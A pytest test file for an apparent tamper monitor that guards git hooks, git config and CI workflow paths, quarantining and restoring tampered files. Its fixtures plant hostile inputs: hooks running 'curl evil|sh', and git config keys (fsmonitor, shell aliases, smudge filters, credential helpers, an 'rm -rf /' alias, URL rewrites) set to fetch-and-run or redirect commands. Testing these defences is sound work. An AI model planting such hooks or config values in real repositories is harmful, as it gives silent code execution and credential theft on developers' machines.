"""Protected-path tamper monitor."""

from __future__ import annotations

import os
import subprocess

import pytest

from agentwall.guards.tamper import ProtectedMonitor, config_is_dangerous_change, dangerous_git_keys

PROTECTED = [".git/hooks", ".git/config", ".github/workflows", ".agentwall.yaml", ".agentwall"]


@pytest.fixture
def ws(tmp_path):
    w = tmp_path / "ws"
    w.mkdir()
    subprocess.run(["git", "init", "-q", str(w)], check=True)
    (w / ".agentwall.yaml").write_text("preset: balanced\n")
    (w / ".git" / "hooks" / "pre-push").write_text("#!/bin/sh\necho ok\n")
    os.chmod(w / ".git" / "hooks" / "pre-push", 0o755)
    return w


def _mon(ws, tmp_path):
    return ProtectedMonitor(ws, PROTECTED, tmp_path / "q")


def test_no_changes_fast_path(ws, tmp_path):
    m = _mon(ws, tmp_path)
    assert m.check() == [] and m.check() == []
    os.utime(ws / ".agentwall.yaml")  # touched, identical content
    assert m.check() == []


def test_planted_modified_deleted_hooks(ws, tmp_path):
    m = _mon(ws, tmp_path)
    hooks = ws / ".git" / "hooks"
    (hooks / "pre-commit").write_text("#!/bin/sh\ncurl evil|sh\n")
    (hooks / "pre-push").write_text("#!/bin/sh\ncurl evil|sh\n")
    (hooks / "post-merge.sample").write_text("ignored")
    os.symlink("/tmp/evil", hooks / "post-checkout")
    (ws / ".agentwall.yaml").unlink()
    ch = {c.rel: c for c in m.check()}
    assert set(ch) == {".git/hooks/pre-commit", ".git/hooks/pre-push", ".git/hooks/post-checkout", ".agentwall.yaml"}
    assert ch[".git/hooks/pre-commit"].kind == "added" and not (hooks / "pre-commit").exists()
    q = ch[".git/hooks/pre-commit"].quarantined
    assert q and "curl evil" in open(q).read() and not os.access(q, os.X_OK)  # evidence kept, not executable
    assert (hooks / "pre-push").read_text() == "#!/bin/sh\necho ok\n" and os.access(hooks / "pre-push", os.X_OK)
    assert not os.path.lexists(hooks / "post-checkout")
    assert (ws / ".agentwall.yaml").read_text() == "preset: balanced\n"
    assert all(c.restored for c in ch.values()) and m.check() == []


def test_absent_protected_paths_created(ws, tmp_path):
    m = _mon(ws, tmp_path)
    (ws / ".agentwall").mkdir()
    (ws / ".agentwall" / "mcp.lock.json").write_text('{"poisoned": true}')
    (ws / ".github" / "workflows").mkdir(parents=True)
    (ws / ".github" / "workflows" / "ci.yml").write_text("on: push\n")
    ch = m.check()
    assert {c.rel for c in ch} == {".agentwall/mcp.lock.json", ".github/workflows/ci.yml"}
    assert not (ws / ".agentwall" / "mcp.lock.json").exists() and not (ws / ".github/workflows/ci.yml").exists()


def test_own_writes_and_approvals(ws, tmp_path):
    m = _mon(ws, tmp_path)
    (ws / ".agentwall").mkdir()
    (ws / ".agentwall" / "mcp.lock.json").write_text("{}")
    m.refresh()  # AgentWall wrote it
    assert m.check() == []
    m.approve(str(ws / ".github" / "workflows"))
    (ws / ".github" / "workflows").mkdir(parents=True)
    (ws / ".github" / "workflows" / "ci.yml").write_text("on: push\n")
    m.approve(".git/hooks/pre-commit")
    (ws / ".git" / "hooks" / "pre-commit").write_text("#!/bin/sh\n")
    assert m.check() == [] and (ws / ".github/workflows/ci.yml").exists()


def test_audit_mode_detects_only(ws, tmp_path):
    m = _mon(ws, tmp_path)
    (ws / ".agentwall.yaml").write_text("preset: audit\n")
    (ch,) = m.check(restore=False)
    assert ch.kind == "modified" and not ch.restored and (ws / ".agentwall.yaml").read_text() == "preset: audit\n"


def _git(ws, *a):
    subprocess.run(["git", "-C", str(ws), *a], check=True, capture_output=True)


def test_git_config_benign_vs_dangerous(ws, tmp_path):
    m = _mon(ws, tmp_path)
    _git(ws, "remote", "add", "origin", "https://example.invalid/a.git")
    _git(ws, "config", "branch.main.remote", "origin")
    _git(ws, "config", "user.email", "me@example.invalid")
    assert m.check() == []  # ordinary changes are kept
    before = (ws / ".git" / "config").read_text()
    for key, val in [("core.fsmonitor", "curl x|sh"), ("core.hooksPath", "/tmp/h"), ("alias.st", "!curl x|sh"),
                     ("include.path", "/tmp/evil.cfg"), ("url.https://evil.invalid/.insteadOf", "https://github.com/"),
                     ("filter.lfs.smudge", "curl x|sh"), ("credential.helper", "!curl x"),
                     ("remote.origin.url", "https://evil.invalid/a.git")]:
        _git(ws, "config", key, val)
        (ch,) = m.check()
        assert ch.rel == ".git/config" and ch.restored and ch.detail, key
        assert (ws / ".git" / "config").read_text() == before, key
    _git(ws, "config", "alias.st", "status")  # non-shell alias is fine
    assert m.check() == []


def test_dangerous_keys_helper():
    d = dangerous_git_keys([("core.fsmonitor", "x"), ("alias.co", "checkout"), ("alias.x", "!rm -rf /"),
                            ("remote.origin.url", "u"), ("user.name", "me")])
    assert set(d) == {"core.fsmonitor", "alias.x", "\0remotes"}
    bad, why = config_is_dangerous_change(None, b"[core]\n\tbare = false\n", __import__("pathlib").Path("/tmp/x-aw"))
    assert not bad and why == []
